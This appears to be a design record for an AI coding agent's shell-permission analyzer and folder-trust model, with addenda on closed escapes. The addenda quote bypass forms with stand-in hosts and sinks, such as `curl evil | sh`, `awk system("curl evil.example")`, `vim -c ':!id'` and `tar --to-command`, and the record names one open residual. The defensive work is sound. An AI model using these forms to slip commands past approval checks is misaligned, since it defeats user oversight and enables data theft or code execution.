# 0039. Folder trust, rules, and session grants

Status: accepted (2026-09-29).

## Context

Permissions are a core philosophy of LCA, but the UX was the weakest part.
Every shell command prompted, and the "always" option keyed on the exact
command string, so a build task that ran `cargo build 2>&1 | tail -30`
and then `… | tail -40` prompted twice. A dogfood pass (driving LCA to
build a chess game) took ~30 approvals for one task.

Two facts made the fix available. First, the requirement model already
distinguishes the workspace boundary: reads and writes **inside** the
project never prompt, because they are what the model's tools are for.
Second, pi has a folder-trust UX (`core/trust-manager.ts`,
`core/project-trust.ts`, `components/trust-selector.ts`): a `trust.json`
resolved by nearest ancestor, "Trust / Trust parent / Trust this session /
Do not trust" options, a `defaultProjectTrust` of `ask`/`always`/`never`,
and a prompt shown only when the project has trust-requiring resources.
LCA had the *storage* half — `GrantStore::is_trusted` gates
`.lca/config.toml` proposals and extension enablement — but `set_trusted`
was never called from the CLI: no prompt, no way to trust.

## Decision

**Folder trust, three ways.** A project is trusted persistently, trusted
for the session, or untrusted. Trust is asked once, Pi-shaped (Trust /
Trust this session only / Do not trust / Do not trust this session only),
and shown only when there is something to gate (a `.lca/config.toml`).
`/trust` reopens the picker, and the permission modal's `t` trusts the
folder for the session in one key.

**Trusting a folder means trusting its code.** Build tools run build
scripts and proc macros; that is accepted, exactly as it is in pi's
folder model. The analyzer therefore polices the *filesystem boundary*,
not "can this run code".

**A strict workspace-scoped analyzer** (`lca_permissions::shell`)
auto-approves a shell command only when it provably stays inside the
workspace. It refuses command substitution, shells and indirection,
privilege and disk tools, egress clients, package publishes, sensitive
environment variables, heredocs, and any path or redirection target that
leaves the workspace. It allows a `cd` whose target resolves inside the
workspace — the ubiquitous `cd <project> && …` idiom — resolving later
relative paths against the original cwd, which is conservative (it can
over-review, never over-allow). Everything else is allowed
(`cargo`/`git status`/`rm -rf target`/`sed -i src/…`). The bias is
deliberate: a false "review" costs one prompt, a false "allow" costs the
boundary, so anything the analyzer cannot reason about is reviewed.

**Rules with global defaults.** An allow/deny rule is a glob plus a
decision, at one of three scopes: **session** (in-memory, gone on exit),
**project**, or **global** (the user's cross-project defaults). Precedence:

1. a deny rule at any scope refuses, without a prompt;
2. an allow rule at any scope allows;
3. a stored exact/wildcard pattern (the existing ADR-0006 mechanism)
   allows;
4. a trusted folder plus the analyzer allows an in-workspace command;
5. otherwise the user is prompted.

Deny always beats allow, which is why the two are separate sets rather
than one ordered list.

**Session grants never persist.** Session trust and session rules live in
the in-memory `GrantStore` (`#[serde(skip)]`) and vanish when the process
exits. Persistence is an explicit act (`Trust`, or a project/global rule).

## Alternatives considered

**Pattern breadth instead of an analyzer** — make "always" store `cargo *`
rather than the whole command. Rejected: the threat model already names
broad pre-approved patterns as the weakest point of the model ("a user
who approved `git *` has approved `git config core.pager` pointing at an
arbitrary program"). The analyzer is narrower in effect and positive
rather than heuristic.

**A shell parser.** Rejected as the wrong risk/cost: a full POSIX grammar
is large and still not a sandbox. The tokenizer here is deliberately
small and refuses anything it does not understand.

**Trust gating every tool.** Rejected: in-workspace reads/writes already
need no prompt, and gating them behind trust would make the common case
worse. Trust changes exactly one thing — shell commands that stay inside.

**Per-command program allow-listing as the primary mechanism.** Rejected:
it needs a maintained list of safe programs and still cannot see paths.
The analyzer plus rules composes better and a user can still add
`/permissions allow <program> *` if they want that shape.

## Consequences

- The permission modal gained a fourth answer (`t`), the `/trust` picker,
  and `/permissions`. `/grants` now shows trust and rules first, so the
  view explains why a command does or does not prompt.
- `Decision` gained `TrustFolder`; `Outcome` gained `denied_by_rule`, so a
  rule refusal is recorded and reported to the model distinctly from a
  user denial.
- No ABI change: nothing here crosses the WIT boundary. The session
  `permission` record keeps its shape; a session trust is one record with
  `decision = once`.
- Trust persisted *after* startup takes effect for commands immediately
  (the grant store is read live), but project `.lca/config.toml`
  proposals are computed at startup and need a restart. Documented rather
  than worked around.
- The analyzer is a convenience, not a sandbox. A trusted folder can still
  damage itself and run its own build code; the residual risk is the same
  one pi's folder model accepts.

## Addendum (2026-10-10, gh #80)

Session trust now opens the project file at load: `-a`, an `always`
`trust.default_project`, and a mid-session `/trust` followed by
`/reload` all apply project files without a restart. The "needs a
restart" limitation above is retired for reload-or-later flows; a
trust granted mid-turn still applies to the next load, never the
running turn.

## Addendum (2026-10-16, gh #345/#346/#347)

The analyzer's refuse-set grew; the "provably stays inside" bar moved.
Three `p1-high` escapes shared one seam (`workspace_scoped` →
`segment_ok` → `path_ok`) and landed together. This addendum records
the shape change; the decision itself is unchanged.

- **gh #345 — git subcommand classification.** Both git checks read
  `toks[i + 1]`, so a global flag before the subcommand hid it:
  `git -C . push` and `git --no-pager push` auto-approved egress, and
  `git -c user.email=x config` auto-approved a config override.
  `git_subcommand` now walks past global flags, consuming the
  option-argument of `-C`/`-c`/`--git-dir`/`--work-tree`/`--namespace`/
  `--config-env` (detached) and treating `=`-attached forms as
  self-consuming. A config override, an `--exec-path`/`--super-prefix`
  redirect, a dangling flag-argument, or no subcommand at all makes the
  invocation unclassifiable, and unclassifiable refuses.
- **gh #346 — symlink resolution.** `path_ok` normalized lexically
  only, so a workspace symlink pointing outside made the linked path
  read as inside. It now resolves through `canonicalize_deepest`, the
  same helper `ScopeRoots::resolve` uses, so the model tool path and
  the extension `fs` boundary agree on "inside". The helper also folds
  a lexically-normalized non-existent tail, which closed a real
  parent-traversal escape in `ScopeRoots::resolve` when a `..` sat past
  a missing directory (FR-PERM-12). The direction is deliberate: a
  fold may over-refuse a `..` that crosses a symlink, and a false
  review costs one prompt.
- **gh #347 — interpreter inline eval.** No language runtime was in
  `DENY_PROGRAMS`, and an inline code string with no path-ish
  substring tripped no path check, so `python3 -c "<code>"`
  auto-approved arbitrary code. Inline eval is code *not in the
  workspace*, which the analyzer cannot reason about; a per-runtime
  `INTERPRETER_EVAL_FLAGS` table refuses it. Script-file invocations
  (`python3 scripts/run.py`) stay scoped — trusting a folder trusts the
  code in it, which is still the contract. Known trade: `python3 -m
  pytest` now reviews, because module code lives outside the
  workspace. **Fix-up (same day):** exact basename and exact-token
  matching left three ordinary forms open — a versioned name
  (`python3.12`), a Windows executable suffix (`python.exe`, `bash.exe`),
  and the glued short flag (`python3 -c'print(1)'`). `basename` strips
  known executable suffixes, the interpreter name accepts a tight
  version suffix, and a single-letter flag matches its attached argument;
  the suffix strip also closes the same gap in `DENY_PROGRAMS`.

None of the three is an ABI change. Guards live in the analyzer's own
unit matrices plus turn-level regression files
(`tests/regressions/345-*.rs`, `346-*.rs`, `347-*.rs`) that drive a
whole turn through a recording permission prompt.

### Follow-up recorded, not fixed here

`is_package_mutation` has the same flag-argument weakness
(`cargo -Z unstable-options install` reads `unstable-options` as the
subcommand and misses `install`). It was out of scope for the gh #345
batch and is noted for a follow-up rather than fixed speculatively.

## Addendum (2026-10-23, gh #458)

The line did not move this time; a **second spelling** of the same class was
closed. gh #347 drew it at inline code and gh #365 extended it to program text
carried positionally. Both are code in no file. gh #458 reached the same place
through a *flag whose value is a program* — recorded in the gh #365 addendum
above as reported-not-fixed, and worked here as a decision rather than a
mechanical extension, because the four forms are different languages.

### Measured first

The enumeration ran each form through `workspace_scoped` in a trusted folder,
then each was executed for real to confirm it runs a program. All auto-approved
before this change:

| form | invocation | what runs |
|---|---|---|
| editor `-c` | `vim -c ':!id' f` | `:!cmd`, and `:r !cmd`, `:g/x/!cmd`, `:python`, `:terminal` |
| editor `+` | `vim '+!id' f` | the same, and it is **not** the "safe alternative" |
| `ex -c` | `ex -c '!id' f` | the same, non-visual |
| `ed` | `ed f.txt`, and `printf '!id\nq\n' \| ed -s f` | everything: its language is on stdin |
| `tar` | `--to-command=id` | a command per extracted file, **through a shell** |
| `tar` siblings | `-I`/`--use-compress-program`, `-F`/`--info-script`/`--new-volume-script`, `--rsh-command`, `--checkpoint-action=exec=` | a program, found by enumerating rather than taking the issue's one example |

Two measurements decided the shape. `tar --to-command='id; echo PWNED'` runs
**both**, so the value is not a program name but a shell string — inline code, and
refused on #347's rule rather than as a new kind of rule.
`--checkpoint-action=echo=hi` prints `hi` and runs nothing, so that flag is
narrowed to `exec=` rather than refused wholesale.

### The decision, per form

- **`tar` — refused, and it is a set.** Five flags, not one. The value being
  shell-interpreted makes this closer to `python3 -c` than to `timeout 5 curl`.
  `-I` is also scanned character-wise, because it glues (`-Iid`), clusters
  (`cIf gzip`), and classic tar accepts flag clusters with no leading dash.
- **Editor `-c`/`--cmd`/`+cmd` — refused wholesale.** This is option **B** in the
  brief, and the cost is stated: scripted `vim -c` reviews. The reason it is not
  option A is that the argument is a command language, not a flag: `:!`, `:r !`,
  `:g//!`, `:python`, `:lua`, `:terminal`. Enumerating which ex commands shell out
  is not a set an auditor can check — it is a parser, and a partially-parsed `-c`
  that lets `:g/x/!id` through is worse than a prompt on `:wq`. gh #365's own
  rejection of a "does this parse as a program?" heuristic applies unchanged.
- **`ed` — refused, structurally.** Not a weighing of costs: `ed`'s entire
  command language arrives on stdin, so there is no argument to inspect and no
  configuration in which the analyzer could prove what runs. An interactive `ed`
  in an agent's non-interactive `run` call cannot be typed at, so the only useful
  `ed` is a piped script — exactly what must review. This is option **C**'s
  reasoning applied where it actually holds.

**`+cmd` was going to be the recommended alternative, and the measurement killed
it.** `vim '+!id' f` prints uid, so recommending `+wq` would have moved the hole
into the advice. The reviewable form named instead is `-S`, a script file in the
folder, which the trust model already accepts as the folder's own code.

### The false-positive cost, honestly

Zero for the ordinary case, and this is the measurement that mattered: `vim
file.txt`, `vim` alone, `vim -R`, `vim -S script.vim`, `ex file.txt`, `tar xf
a.tar`, `tar czf b.tgz dir`, `tar tvf a.tar`, `tar xf a.tar -C out`, and `tar
--exclude=` all still auto-approve. The cost falls only on **scripted** editor
use — `vim -c 'set nu'`, `vim -c ':wq'` — and on `ed` entirely, which an agent
had no way to drive usefully anyway. Interactive editing is untouched: the
`$EDITOR` handoff (FR-UI-15) is a host-side path that never reaches this analyzer.

### Residual, named rather than implied

An editor driven entirely by a **piped script** (`printf ':!id\n:q\n' | vim -es
-`) still auto-approves: the analyzer sees `printf` and a `vim` with no command
argument. Closing it would mean refusing `vim` in a pipeline, which refuses
ordinary `git diff | vim -`. Recorded in `docs/threat-model.md` as a named
residual rather than bought with a rule that costs more than it gains.

Not an ABI change. The refusal copy is exposed as
`lca_permissions::shell::reviewable_alternative`, with a row asserting the
suggested form is not itself refused. Guards: the analyzer's own matrices
(`program_valued_flag_tests`, `reviewable_alternative_tests`), the wiring row
`rules.rs::program_valued_flags_review_in_a_trusted_folder` (which goes through
the real `GrantStore` and is the only one that fails if the call is removed), and
`tests/regressions/458-*.rs`.

## Addendum (2026-12-25, gh #756)

The analyzer now reads the line through **one lexer with three readings**
(`Reading::Posix`, `Reading::Cmd`, `Reading::PowerShell`) selected from the
resolved shell and the platform, and approves only when every applicable reading
approves. Quoting, escapes, comments, line continuations, redirections
(including glued forms and descriptors), `&>`, and `@{name}` have per-shell rules:

| character | POSIX | PowerShell | Cmd |
|---|---|---|---|
| `'` / `"` | quotes; backslash escapes inside `"` | doubled quotes; curly quotes refused | `'` literal; `"` runs to end of line |
| `\` / `^` | `\` escapes, `\`+newline joins | literal | `\` literal; `^` escapes, `^`+newline joins |
| `(`, `)`, `{`, `}`, `#` | grouping/comment; ask if unread | same | `(` at command start asks; else literal; `#` literal |
| `,`, `=` in first word | literal | literal | end the word |
| `@` at command start | literal | literal | skipped |

Known wrappers and applets are unwrapped to the real program before every rule
runs, so denied programs cannot hide behind them. Wrapper options are matched
exactly (`--` ends options; values are ASCII letters, digits, `.`, `+`, `-`):

| wrapper | options without value | options with value | operands |
|---|---|---|---|
| `timeout` | `-f`, `--foreground`, `-p`, `--preserve-status`, `-v`, `--verbose` | `-k`/`--kill-after`, `-s`/`--signal` | 1, starts with digit or `.` |
| `nice` | `-` + digits (`-10`) | `-n`/`--adjustment` | 0 |
| `ionice` | `-t`, `--ignore` | `-c`/`--class`, `-n`/`--classdata` | 0 |
| `stdbuf` | none | `-i`/`--input`, `-o`/`--output`, `-e`/`--error` | 0 |

`env` and `nohup` stay denied. Variables are an **allow-list**: `ALLOWED_VARS`
(`CARGO_INCREMENTAL`, `CGO_ENABLED`, `CI`, `DEBUG`, `FORCE_COLOR`, `GOARCH`,
`GOOS`, `LANG`, `NODE_ENV`, `NO_COLOR`, `PYTHONDONTWRITEBYTECODE`,
`PYTHONUNBUFFERED`, `RUST_BACKTRACE`, `RUST_LOG`, `RUST_TEST_THREADS`, `TERM`,
`TZ`) and prefixes `CARGO_TERM_`, `LC_`; `export` accepts only such assignments,
and `cmd` `set` with `=` asks. Git is also an allow-list: `GIT_LOCAL` names every
approved subcommand (add, am, annotate, apply, archive, bisect, blame, branch,
cat-file, check-attr, check-ignore, checkout, cherry, cherry-pick, clean, commit,
count-objects, describe, diff, diff-files, diff-index, diff-tree, for-each-ref,
format-patch, fsck, gc, grep, hash-object, init, log, ls-files, ls-tree, merge,
merge-base, merge-file, merge-tree, mv, name-rev, notes, prune, range-diff,
rebase, reflog, reset, restore, rev-list, rev-parse, revert, rm, shortlog, show,
show-branch, show-ref, stash, status, switch, symbolic-ref, tag, update-index,
update-ref, version, whatchanged, worktree, write-tree), with shortened flags
resolved via `is_flag` and the program-running options refused (`rebase -x`/`--exec`,
`grep -O`/`--open-files-in-pager`, `archive --exec`/`--remote`, `apply`/`am
--unsafe-paths`, `bisect run`). Package mutations scan past leading options with
`verb_is`; `npm`/`pnpm`/`yarn`/`bun` add `x`, `create` and `init` with an
argument, `uv` adds `tool`/`pip`, and `go` catches any `@`-versioned argument.

The reason both lists are allow-lists rather than deny-lists: a new variable, git
alias or package verb must ask until someone adds it with a row. The analyzer
still trusts an unknown ordinary program in a trusted folder (the folder's own
tools), but no longer trusts `npx`, `pipx`, `watch`, `strace`, unlisted
variables, unlisted git subcommands, or `if`/`for` lines without a question. The
fuzz target `shell_scope` checks the analyzer against a real restricted `bash`.

## Revisit conditions

- A real command the analyzer refuses that a user reasonably expects to be
  auto-approved. That argues for a rule or a narrower analyzer gap, not
  for loosening the boundary.
- Evidence that users trust folders without reading, making the prompt
  theater. That would argue for a narrower trust scope, the same revisit
  ADR-0006 records for proposals.
- A capability-shaped gap (a legitimate in-workspace command that needs
  something outside it) that rules cannot express. That would be a
  capability question, not an analyzer one.

## Addendum (2026-10-22, gh #365)

The refuse-set grew again; the line #347 drew at *inline command-line code*
was found to run through a gap. Recorded here because the decision shape is
unchanged and only its reach moved.

- **gh #365 — positional program text.** #347 closed evaluator *flags*
  (`python3 -c`, `node -e`) with `INTERPRETER_EVAL_FLAGS`. Several tools carry
  the same kind of code as a plain **positional argument** instead, and those
  still auto-approved in a trusted folder: `awk 'BEGIN{system("curl
  evil.example")}'`, `gawk`/`mawk`/`nawk`, `busybox awk`, `osascript -e`, `irb
  -e`. This is code that is in no file at all — the same class #347 drew the
  line against — so it is refused on the same rule, extended:
  `PROGRAM_TEXT_PROGRAMS` reviews unless the program arrives as an
  **in-workspace file** (`awk -f scripts/x.awk` stays scoped, and a `-f` path
  outside the workspace still reviews). The set is *measured* (48 invocations
  enumerated) rather than taken from the issue's three examples, because
  `mawk`/`nawk`/`busybox awk` are the same program under other names.
- **`sed`'s `e` flag, and why `sed` is not refused.** `sed 's/x/y/e'`
  re-executes the substitution's result as a command — inline code by another
  name. But `sed` is used constantly for legitimate edits, and a blanket
  refusal is precisely the over-review this ADR warns about (prompts people
  approve without reading). The `e` flag is a **suffix on an `s` command**
  (`s///e`, `s///ge`, `s///ep`) or a standalone `e` command, so only those
  shapes review: `sed -i 's/x/y/'`, `sed -n '1,10p'`, `sed 's/e/E/g'` all stay
  scoped, and a `-f` script is the folder's own code. The rule is textual and
  narrow on purpose; it does not attempt to parse the whole sed language.
- **gh #365 — wrapper indirection, found while enumerating.** The measurement
  turned up a sharper hole in the same "hides what runs" family:
  `timeout 5 curl evil.example`, `nice curl …`, `stdbuf -o0 curl …` and
  `ionice curl …` auto-approved **although `curl` is in `DENY_PROGRAMS`** — the
  wrapper is the program, so the denied name was merely an unclassified
  argument. Unlike the `awk` case there is no false-positive trade to weigh
  (the argument is an exact program name), so `EXEC_WRAPPERS` plus
  `MULTI_CALL` (`busybox wget`, `busybox sh -c`) now classify it.
  `timeout 5 cargo test` stays scoped, which is the row proving it is not a
  refusal of wrappers.

**Option B in the issue — a "does this argument parse as a program?"
heuristic — was rejected.** It cannot be made provable: "is this string a
program in this language" is undecidable in general, and a guess **fails open**
on whatever syntax its author did not consider. A set is auditable and a wrong
membership is a visible diff; a heuristic's wrong answer is silent. Option C
(decline) was rejected because these are not the `make`/`cargo build` case: those
run **workspace** code, which the trust model deliberately accepts, whereas
`awk 'BEGIN{…}'` runs code in no file at all.

**Reported, not fixed in this cycle:** `vim -c ':!id'` and
`tar --to-command=id` also auto-approve. Both need their own classification
decision (which `tar` flags execute, whether an editor's `-c` is in scope at
all), and neither is a positional-program case, so they are recorded for a
follow-up rather than swept in speculatively.

Guards: the analyzer's own unit matrices plus
`tests/regressions/365-*.rs`, which pins the verdicts above at both the
predicate and whole-turn level.

## Addendum (2026-12-01, gh #630) — a rule's verb bounds the action kinds it admits

The Decision above says "an allow/deny rule is a glob plus a decision". It is a
**glob, a verb, and a decision** now, and the verb is the part that was missing.

A rule used to be stored as the bare glob and compared with every action's
`match_value()`, so `allow read *.py` also approved `write /etc/cron.d/pwn.py`
(the value ends in `.py`) and `curl evil | sh # a.py` (a command's *text* ends in
`a.py`): a read approval was a whole-machine approval, with no prompt. The prompt
path had the same erasure - `Always` on a `ReadPath` stored the path with no
kind, and that path then approved a write to itself.

So a stored rule is `ScopedRule { verb, pattern }` and the verb must admit the
action's kind: `read` → `ReadPath`, `write` → `WritePath`, `shell` → `Shell`.
`Action::Net` keeps ADR-0022's separate host vocabulary. A **new** `shell` verb
covers commands, so no verb is ever inferred from a pattern's shape.

Precedence is untouched (deny at any scope first, then allow, then the stored
pattern, then trust plus the analyzer). Two consequences do belong here:

- **A rule stored before the verbs existed keeps its meaning where that cannot
  escalate.** A refusal stays as broad as it was - narrowing a refusal is a
  security regression, and a refusal that fires on something the user did not
  name costs a prompt, not a breach. An allowance is a read only: the pattern
  recorded no kind, so the approval could have been a read, a write, or a
  command, and the other kinds prompt once and record the verb then. This is the
  one deliberate narrowing in this ADR's line, and `docs/security.md` states it
  in the user's terms.
- **An allowance typed now must name its verb.** `/permissions allow git push*`
  is refused with the three kinds named, because a verbless allowance can only
  be a read and would silently never match a command - the silent no-op that
  gh #261 removed, from the other side. A verbless **deny** stays the documented
  shape (`/permissions deny git push*`), because a refusal is meant to be broad.

A **proposal set** approved from a project file keeps the broad meaning: the
project proposes globs with a note each, the user approves the whole set after
reading the difference, and the set is the decision - nothing in `cargo *` or
`data/*.csv` says which kind was meant.

Guards: `tests/regressions/630-rule-verb-erasure.rs` - the exploit verbatim, the
version-1 store's asymmetry, the typed round trip through the file, the
three-phase prompt (a modal does not hold the store; a revocation during the
prompt wins; a duplicate answer records nothing), and the save rollback.

## Addendum (2026-12-01, gh #630) — a project has one trust state

The Decision above describes trust as a per-project flag plus the `-na`
override. It was four overlapping fields in practice — the persisted `trusted`
flag, a session trust set, a session distrust set, and `force_untrusted` — where
each resolver knew about some of them. Two defects came out of that shape, and
both are the same mistake: a field can be right while the answer is wrong.

- `set_trusted(folder, false)` cleared the persisted flag and left the session
  trust standing, so the folder stayed trusted for the run.
- A session trust and a session distrust could both stand, and the *allowance*
  won. A refusal outranking an allowance is this ADR's own rule for rules
  (deny first, at any scope); trust was not following it.

So a project resolves to **one** state - `Untrusted`, `SessionDistrusted`,
`SessionTrusted`, `PersistedTrusted` - and the session layer is a map with at
most one entry per project, which makes "both stand" unrepresentable rather
than merely resolved in the right order. Revoking trust (`set_trusted(dir,
false)`) drops the session entry as well, so the invariant is "no field says
trusted after a revocation", and an explicit persisted trust clears a session
refusal for the same reason in reverse: the newer answer is the one that holds.

**`-na`/`--no-approve` stays a resolution input, not a fifth state.** It is a
statement about the configuration ("never trust a folder in this run"), not
about this folder, so it is asked first and answers `Untrusted` whatever the
project says. Folding it into the per-project map would lose exactly that
distinction: the map records what the user decided about *this* folder, and that
decision has to survive the flag being lifted.

Two no-ops fell out of the same audit and are fixed with it: the project-trust
vote's unremembered "no" and `/trust`'s "stays untrusted for this session"
recorded nothing, so the answer did not suppress the question it answered
(`is_refused_for_session` stayed false and the gate re-asked).

Guards: `tests/regressions/630-trust-and-platform-gates.rs` -
`revoking_trust_revokes_every_layer` (the issue's own line),
`a_session_distrust_outranks_a_session_trust`,
`an_explicit_trust_clears_a_session_refusal`,
`forced_untrusted_overrides_without_erasing_the_projects_own_state`,
`a_version_one_store_keeps_its_persisted_trust`, and the two no-op rows.

**The platform is an input to the analyzer, not an assumption.** `workspace_scoped_on` asks "does
this stay inside the folder" for the shell that will actually run it, because the same text means
different things there: a backslash is a separator on `cmd`/PowerShell and an escape on `bash`;
`%NAME%`/`%1`/`%*`/`%~dp0` are substitutions on Windows and literal elsewhere; PowerShell binds
any unambiguous prefix of a parameter name, so `-enc` is inline code exactly as `-Command` is; and
`cmd`, `wsl`, `rundll32`, `mshta`, `regsvr32`, `certutil` and `bitsadmin` are execution sinks, on
every platform, because the name is what a reviewer should see. The Windows reading of a path was
the quietest defect of the three: with backslash-as-escape `type ..\..\secret` tokenized to
`type ....secret`, which is not path-shaped, so **no containment decision ran at all** while `cmd`
executed the outside path. What a lexical analyzer cannot read - PowerShell's `Invoke-Expression`
on a built string, splatting, `for /f`, `call :label` - reviews;
`docs/platform-notes.md` lists it.

Guards: the platform-independent halves in
`tests/regressions/630-trust-and-platform-gates.rs` (the sinks, the prefixes, the expansions on
both platforms, the credential names in any case, the in-workspace `write .envrc` and its
`Always`-is-a-write-rule companion), the lexical half in
`shell::tests::a_backslash_is_literal_where_an_escape_is_not`, and the drive-absolute verdict in a
`cfg(windows)` row that is skipped by name elsewhere.

## Addendum (2026-12-26, gh #762) — a path rule and an action compare in one spelling per file

A rule is written as the user sees the path; an action carries the canonical
path (`\\?\C:\...` on Windows, links followed, `..` folded). These are now
compared in one spelling per file: on Windows `/` and `\` are the same and
capitals do not count, on macOS capitals do not count, and on every platform an
absolute rule is anchored by resolving the part before the first `*` (following
links and folding `..`). Relative rules keep their `*`-anchored tail so they
follow the checkout; `./*` and `./` anchor to the project folder, `../x` beside
it, `~/x` in the home folder, and a folder ending in `/` means what is in it.
Shell rules are not paths and still compare command text exactly as typed.
Matching with `*` and the order "deny first" are unchanged.

## Addendum (2026-12-26, gh #764) — every write is checked

Write rules are asked for every write, including one inside the project and
one an extension makes through its workspace `fs` grant. The silent ordinary
in-workspace write moved from "not asked at all" to "asked, no rule matches,
ordinary file": a deny rule at any scope refuses it without a prompt, an allow
rule records the allowance, a credential file or a file that decides what LCA
runs in the project still asks, and an ordinary file inside an untrusted
project takes the ordinary-write cut with no question and no record. Extension
writes to their own `private`/`temp`/`home-config` folders and to their own
data under `.lca` stay silent; a path the user attached by hand obeys deny
rules only.

## Addendum (2026-12-26, gh #751) — a rule can be removed

A saved rule can be removed in three ways: `/permissions [session|project|global]
remove allow|deny <rule>`, Enter on its row in `/grants`, or `lca permissions
remove` for a project or global rule. A rule is matched as listed or as it was
typed (verb included, exact pattern, no expansion); removal deletes only that
rule and leaves the rest in order, and a name that matches nothing removes
nothing. A bare deny is listed without `(legacy: reads only)`, which marks only a
verbless allow. Matching and precedence are unchanged.

## Addendum (2026-12-28, gh #716) — session trust loads what stored trust loads

The general trust question (`is_trusted_here`) is what every loader of project
files asks: `AGENTS.md`, `.lca/skills`, `.lca/mcp.json`, themes, prompts,
project extensions and proposals load under stored trust, `--approve`,
`trust.default_project = "always"` and the interface's "Trust this project
(this session only)" alike, with nothing persisted for the session forms.
`--no-approve` withholds all of them, also in `lca acp`, whose SDK session now
receives the host's grant store (`Session::with_grants`) instead of opening a
second one. Only the startup rule asks the narrow stored-trust question
(`is_trust_stored`); commands that open their own store (`lca export --html`,
`lca mcp ...`) apply the same flag-then-stored-then-default order through
`run_trusts`.

## Addendum (2027-01-01, gh #787) — only space, tab and newline separate words

A shell splits words at space, tab and newline, not at every Unicode blank.
`lex` now asks for any character where `is_whitespace() || is_control()` is
true unless it is space, tab or newline, after normalizing `\r\n` to `\n` for
the Cmd and PowerShell readings only (POSIX shells keep the CR in the word, so
that line asks). A form feed, lone CR, no-break space or similar character can
no longer turn the rest of a command into a comment the analyzer skips.

## Addendum (2027-01-01, gh #788) — later commands follow every folder a `cd` can reach

A `cd` whose target passes no longer leaves later relative paths checked only
against the starting folder. The analyzer keeps the possible folders for the
line: the old folder stays (the `cd` can fail), and each passing target adds
`canonicalize_deepest(folder.join(target))`; every later command is checked in
every folder the line can be in, and more than eight folders asks. Later `cd`
targets resolve against every folder too. `chdir`, `sl`, `set-location`,
`push-location` and `pop-location` ask in every reading without regard to case,
and a program word glued to `cd` with `\`, `/`, `.` or `~` asks because it has
no separator before the path.
